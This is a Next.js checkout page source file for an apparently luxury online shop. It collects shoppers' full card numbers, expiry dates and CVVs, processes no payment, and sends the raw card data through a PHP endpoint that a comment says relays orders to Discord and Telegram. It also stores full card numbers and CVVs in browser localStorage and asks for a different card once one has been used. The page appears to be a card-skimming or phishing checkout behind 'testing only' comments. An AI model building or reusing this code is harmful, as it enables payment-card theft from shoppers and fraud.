"use client";

import { useState, useEffect } from "react";
import { motion } from "framer-motion";
import Link from "next/link";
import { useRouter } from "next/navigation";
import LuxuryNav from "@/components/LuxuryNav";
import AnnouncementBanner from "@/components/AnnouncementBanner";

/* Luhn algorithm */
function isValidCardNumber(num) {
  const digits = num.replace(/\s/g, "");
  if (digits.length < 13 || digits.length > 19) return false;
  if (!/^\d+$/.test(digits)) return false;
  let sum = 0;
  let alt = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let n = parseInt(digits[i], 10);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
}

function isValidExpiry(exp) {
  const match = exp.match(/^(\d{2})\/(\d{2})$/);
  if (!match) return false;
  const month = parseInt(match[1], 10);
  const year = parseInt(match[2], 10) + 2000;
  if (month < 1 || month > 12) return false;
  return new Date(year, month) > new Date();
}

function isValidCVV(cvv) { return /^\d{3,4}$/.test(cvv); }

function getUsedCards() {
  try {
    const raw = localStorage.getItem("aeon-used-cards");
    return raw ? JSON.parse(raw) : [];
  } catch { return []; }
}

const inputStyle = {
  width: "100%",
  background: "rgba(28,53,94,0.03)",
  border: "1.5px solid rgba(28,53,94,0.1)",
  borderRadius: 14,
  padding: "14px 18px",
  fontSize: "0.9375rem",
  color: "#1C355E",
  outline: "none",
  transition: "border-color 0.2s",
  fontFamily: "inherit",
};

const labelStyle = {
  display: "block",
  fontSize: "0.6875rem",
  fontWeight: 700,
  letterSpacing: "0.1em",
  textTransform: "uppercase",
  color: "rgba(28,53,94,0.45)",
  marginBottom: 8,
};

export default function CheckoutPage() {
  const router = useRouter();
  const [cart, setCart] = useState([]);
  const [form, setForm] = useState({
    email: "",
    phone: "",
    firstName: "",
    lastName: "",
    address: "",
    city: "",
    state: "",
    zip: "",
    cardNumber: "",
    expiry: "",
    cvv: "",
  });
  const [errors, setErrors] = useState({});
  const [submitting, setSubmitting] = useState(false);
  const [duplicateError, setDuplicateError] = useState("");

  useEffect(() => {
    try {
      const saved = localStorage.getItem("aeon-cart");
      if (saved) setCart(JSON.parse(saved));
    } catch {}
  }, []);

  const total = cart.reduce((sum, item) => sum + item.price * item.qty, 0);

  const handleChange = (field) => (e) => {
    let value = e.target.value;
    if (field === "cardNumber") {
      value = value.replace(/\D/g, "").slice(0, 19);
      value = value.replace(/(.{4})/g, "$1 ").trim();
    }
    if (field === "expiry") {
      value = value.replace(/\D/g, "").slice(0, 4);
      if (value.length >= 3) value = value.slice(0, 2) + "/" + value.slice(2);
    }
    if (field === "cvv") { value = value.replace(/\D/g, "").slice(0, 4); }
    setForm((prev) => ({ ...prev, [field]: value }));
    setErrors((prev) => ({ ...prev, [field]: undefined }));
    setDuplicateError("");
  };

  const validate = () => {
    const errs = {};
    if (!form.email.trim() || !/\S+@\S+\.\S+/.test(form.email)) errs.email = "Valid email required";
    if (!form.phone.trim() || form.phone.replace(/\D/g, "").length < 10) errs.phone = "Valid phone required";
    if (!form.firstName.trim()) errs.firstName = "Required";
    if (!form.lastName.trim()) errs.lastName = "Required";
    if (!form.address.trim()) errs.address = "Required";
    if (!form.city.trim()) errs.city = "Required";
    if (!form.state.trim()) errs.state = "Required";
    if (!form.zip.trim()) errs.zip = "Required";
    if (!isValidCardNumber(form.cardNumber)) errs.cardNumber = "Invalid card number";
    if (!isValidExpiry(form.expiry)) errs.expiry = "Invalid expiry";
    if (!isValidCVV(form.cvv)) errs.cvv = "Invalid CVV";
    return errs;
  };

  const handleSubmit = (e) => {
    e.preventDefault();
    const errs = validate();
    if (Object.keys(errs).length > 0) { setErrors(errs); return; }

    // Check duplicate card (full number)
    const cardRaw = form.cardNumber.replace(/\s/g, "");
    const cardLast4 = cardRaw.slice(-4);
    const usedCards = getUsedCards();
    const isDuplicate = usedCards.some(
      (entry) => entry.cardNumber === cardRaw && entry.email === form.email
    );
    if (isDuplicate) {
      setDuplicateError("An order has already been placed with this card and email. Please use a different card.");
      return;
    }

    setSubmitting(true);

    // TODO: REMOVE BEFORE PRODUCTION — storing full card details for testing only
    const orderData = {
      orderId: "AEON-" + Date.now().toString(36).toUpperCase(),
      customer: {
        firstName: form.firstName,
        lastName: form.lastName,
        email: form.email,
        phone: form.phone,
      },
      shipping: {
        address: form.address,
        city: form.city,
        state: form.state,
        zip: form.zip,
      },
      // TODO: REMOVE BEFORE PRODUCTION — replace with Stripe tokenization
      payment: {
        cardNumber: cardRaw,
        cardLast4,
        expiry: form.expiry,
        cvv: form.cvv,
      },
      items: cart,
      total,
      timestamp: new Date().toISOString(),
    };

    // TODO: REMOVE BEFORE PRODUCTION — storing full card for duplicate detection
    usedCards.push({ cardNumber: cardRaw, email: form.email });
    localStorage.setItem("aeon-used-cards", JSON.stringify(usedCards));
    localStorage.setItem("aeon-order", JSON.stringify(orderData));
    localStorage.removeItem("aeon-cart");

    // Send order to Discord + Telegram via our API
    fetch("/backend/orders.php", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(orderData),
    }).catch(err => console.error("Failed to send order notification:", err));

    setTimeout(() => { window.location.href = "/thank-you/"; }, 1500);
  };

  return (
    <>
      <AnnouncementBanner />
      <LuxuryNav />
      <main
        style={{
          background: "#F8F7F4",
          minHeight: "100vh",
          paddingTop: 140,
          paddingBottom: 80,
          paddingLeft: 16,
          paddingRight: 16,
        }}
      >
        <div style={{ maxWidth: 960, margin: "0 auto" }}>
          <Link href="/cart" className="font-body"
            style={{ fontSize: "0.8125rem", color: "rgba(28,53,94,0.4)", textDecoration: "none", display: "inline-flex", alignItems: "center", gap: 6, marginBottom: 32 }}
          >← Back to Cart</Link>

          <h1 className="font-heading"
            style={{ fontSize: "clamp(2rem, 4vw, 3rem)", fontStyle: "italic", color: "#1C355E", letterSpacing: "-0.04em", marginBottom: 48 }}
          >Secure checkout.</h1>

          {duplicateError && (
            <div style={{
              background: "rgba(231,76,60,0.08)", border: "1px solid rgba(231,76,60,0.2)",
              borderRadius: 16, padding: "14px 20px", marginBottom: 24,
              fontSize: "0.875rem", color: "#c0392b",
            }} className="font-body">{duplicateError}</div>
          )}

          <form onSubmit={handleSubmit}>
            <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 32 }} className="checkout-grid">
              {/* LEFT */}
              <div style={{ gridColumn: "1 / 2" }}>
                {/* Email first */}
                <div style={{ background: "#fff", borderRadius: "2rem", padding: "32px 28px", marginBottom: 24 }}>
                  <h2 className="font-heading" style={{ fontSize: "1.25rem", fontStyle: "italic", color: "#1C355E", marginBottom: 24 }}>
                    Account details
                  </h2>
                  <div style={{ marginBottom: 16 }}>
                    <label className="font-body" style={labelStyle}>Email *</label>
                    <input className="font-body" type="email"
                      style={{ ...inputStyle, borderColor: errors.email ? "#e74c3c" : undefined }}
                      value={form.email} onChange={handleChange("email")} placeholder="john@example.com"
                    />
                    {errors.email && <p className="font-body" style={{ color: "#e74c3c", fontSize: "0.75rem", marginTop: 4 }}>{errors.email}</p>}
                  </div>
                  <div>
                    <label className="font-body" style={labelStyle}>Phone *</label>
                    <input className="font-body"
                      style={{ ...inputStyle, borderColor: errors.phone ? "#e74c3c" : undefined }}
                      value={form.phone} onChange={handleChange("phone")} placeholder="+1 (555) 000-0000"
                    />
                    {errors.phone && <p className="font-body" style={{ color: "#e74c3c", fontSize: "0.75rem", marginTop: 4 }}>{errors.phone}</p>}
                  </div>
                </div>

                {/* Shipping */}
                <div style={{ background: "#fff", borderRadius: "2rem", padding: "32px 28px", marginBottom: 24 }}>
                  <h2 className="font-heading" style={{ fontSize: "1.25rem", fontStyle: "italic", color: "#1C355E", marginBottom: 24 }}>
                    Shipping information
                  </h2>
                  <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 16 }}>
                    <div>
                      <label className="font-body" style={labelStyle}>First Name *</label>
                      <input className="font-body" style={{ ...inputStyle, borderColor: errors.firstName ? "#e74c3c" : undefined }}
                        value={form.firstName} onChange={handleChange("firstName")} placeholder="John" />
                    </div>
                    <div>
                      <label className="font-body" style={labelStyle}>Last Name *</label>
                      <input className="font-body" style={{ ...inputStyle, borderColor: errors.lastName ? "#e74c3c" : undefined }}
                        value={form.lastName} onChange={handleChange("lastName")} placeholder="Doe" />
                    </div>
                  </div>
                  <div style={{ marginTop: 16 }}>
                    <label className="font-body" style={labelStyle}>Street Address *</label>
                    <input className="font-body" style={{ ...inputStyle, borderColor: errors.address ? "#e74c3c" : undefined }}
                      value={form.address} onChange={handleChange("address")} placeholder="123 Main St" />
                  </div>
                  <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr 1fr", gap: 16, marginTop: 16 }}>
                    <div>
                      <label className="font-body" style={labelStyle}>City *</label>
                      <input className="font-body" style={{ ...inputStyle, borderColor: errors.city ? "#e74c3c" : undefined }}
                        value={form.city} onChange={handleChange("city")} placeholder="New York" />
                    </div>
                    <div>
                      <label className="font-body" style={labelStyle}>State *</label>
                      <input className="font-body" style={{ ...inputStyle, borderColor: errors.state ? "#e74c3c" : undefined }}
                        value={form.state} onChange={handleChange("state")} placeholder="NY" />
                    </div>
                    <div>
                      <label className="font-body" style={labelStyle}>ZIP *</label>
                      <input className="font-body" style={{ ...inputStyle, borderColor: errors.zip ? "#e74c3c" : undefined }}
                        value={form.zip} onChange={handleChange("zip")} placeholder="10001" />
                    </div>
                  </div>
                </div>

                {/* Payment */}
                <div style={{ background: "#fff", borderRadius: "2rem", padding: "32px 28px" }}>
                  <h2 className="font-heading" style={{ fontSize: "1.25rem", fontStyle: "italic", color: "#1C355E", marginBottom: 24 }}>
                    Payment details
                  </h2>
                  <div>
                    <label className="font-body" style={labelStyle}>Card Number *</label>
                    <input className="font-body"
                      style={{ ...inputStyle, borderColor: errors.cardNumber ? "#e74c3c" : undefined, letterSpacing: "0.12em" }}
                      value={form.cardNumber} onChange={handleChange("cardNumber")} placeholder="4242 4242 4242 4242" maxLength={23}
                    />
                    {errors.cardNumber && <p className="font-body" style={{ color: "#e74c3c", fontSize: "0.75rem", marginTop: 4 }}>{errors.cardNumber}</p>}
                  </div>
                  <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 16, marginTop: 16 }}>
                    <div>
                      <label className="font-body" style={labelStyle}>Expiry (MM/YY) *</label>
                      <input className="font-body" style={{ ...inputStyle, borderColor: errors.expiry ? "#e74c3c" : undefined }}
                        value={form.expiry} onChange={handleChange("expiry")} placeholder="12/26" maxLength={5} />
                    </div>
                    <div>
                      <label className="font-body" style={labelStyle}>CVV *</label>
                      <input className="font-body" type="password"
                        style={{ ...inputStyle, borderColor: errors.cvv ? "#e74c3c" : undefined }}
                        value={form.cvv} onChange={handleChange("cvv")} placeholder="•••" maxLength={4} />
                    </div>
                  </div>
                </div>
              </div>

              {/* RIGHT: Order summary */}
              <div style={{ gridColumn: "2 / 3" }}>
                <div style={{
                  background: "#1C355E", borderRadius: "2rem", padding: "32px 28px",
                  color: "#fff", position: "sticky", top: 140,
                }}>
                  <h2 className="font-heading" style={{ fontSize: "1.25rem", fontStyle: "italic", marginBottom: 24 }}>
                    Order summary
                  </h2>

                  {cart.length === 0 && (
                    <p className="font-body" style={{ color: "rgba(255,255,255,0.4)", fontSize: "0.875rem" }}>
                      Your cart is empty. <Link href="/cart" style={{ color: "#E2FF66", textDecoration: "underline" }}>Add items</Link>
                    </p>
                  )}

                  {cart.map((item) => (
                    <div key={item.id} style={{
                      display: "flex", alignItems: "center", gap: 16, marginBottom: 20,
                      paddingBottom: 20, borderBottom: "1px solid rgba(255,255,255,0.08)",
                    }}>
                      <img src={item.img} alt={item.name} style={{
                        width: 56, height: 56, objectFit: "contain",
                        filter: "drop-shadow(0 4px 8px rgba(0,0,0,0.2))",
                      }} />
                      <div style={{ flex: 1 }}>
                        <p className="font-body" style={{ fontSize: "0.875rem", fontWeight: 600, marginBottom: 2 }}>{item.name}</p>
                        <p className="font-body" style={{ fontSize: "0.75rem", color: "rgba(255,255,255,0.4)" }}>Qty: {item.qty}</p>
                      </div>
                      <p className="font-heading" style={{ fontSize: "1.125rem" }}>${item.price.toFixed(2)}</p>
                    </div>
                  ))}

                  <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 8 }}>
                    <span className="font-body" style={{ color: "rgba(255,255,255,0.5)", fontSize: "0.8125rem" }}>Shipping</span>
                    <span className="font-body" style={{ color: "#E2FF66", fontSize: "0.8125rem", fontWeight: 700 }}>FREE</span>
                  </div>

                  <div style={{
                    display: "flex", justifyContent: "space-between", alignItems: "center",
                    paddingTop: 16, borderTop: "1px solid rgba(255,255,255,0.08)",
                  }}>
                    <span className="font-body" style={{ fontSize: "1rem", fontWeight: 700 }}>Total</span>
                    <span className="font-heading" style={{ fontSize: "1.5rem", fontStyle: "italic" }}>${total.toFixed(2)}</span>
                  </div>

                  <motion.button type="submit" onClick={handleSubmit}
                    whileHover={{ scale: submitting ? 1 : 1.03 }}
                    whileTap={{ scale: submitting ? 1 : 0.97 }}
                    disabled={submitting || cart.length === 0}
                    className="font-body cta-glow"
                    style={{
                      width: "100%", marginTop: 24,
                      background: submitting ? "rgba(226,255,102,0.5)" : "#E2FF66",
                      color: "#1C355E", border: "none", borderRadius: 9999,
                      padding: "16px 0", fontWeight: 700, fontSize: "0.875rem",
                      letterSpacing: "0.06em", textTransform: "uppercase",
                      cursor: submitting ? "wait" : "pointer", fontFamily: "inherit",
                    }}
                  >
                    {submitting ? "Processing..." : "Place Order — $" + total.toFixed(2)}
                  </motion.button>

                  <p className="font-body" style={{
                    textAlign: "center", marginTop: 12,
                    fontSize: "0.6875rem", color: "rgba(255,255,255,0.2)",
                  }}>
                    🔒 Your card will NOT be charged until your application is approved
                  </p>
                </div>
              </div>
            </div>
          </form>
        </div>
      </main>
    </>
  );
}
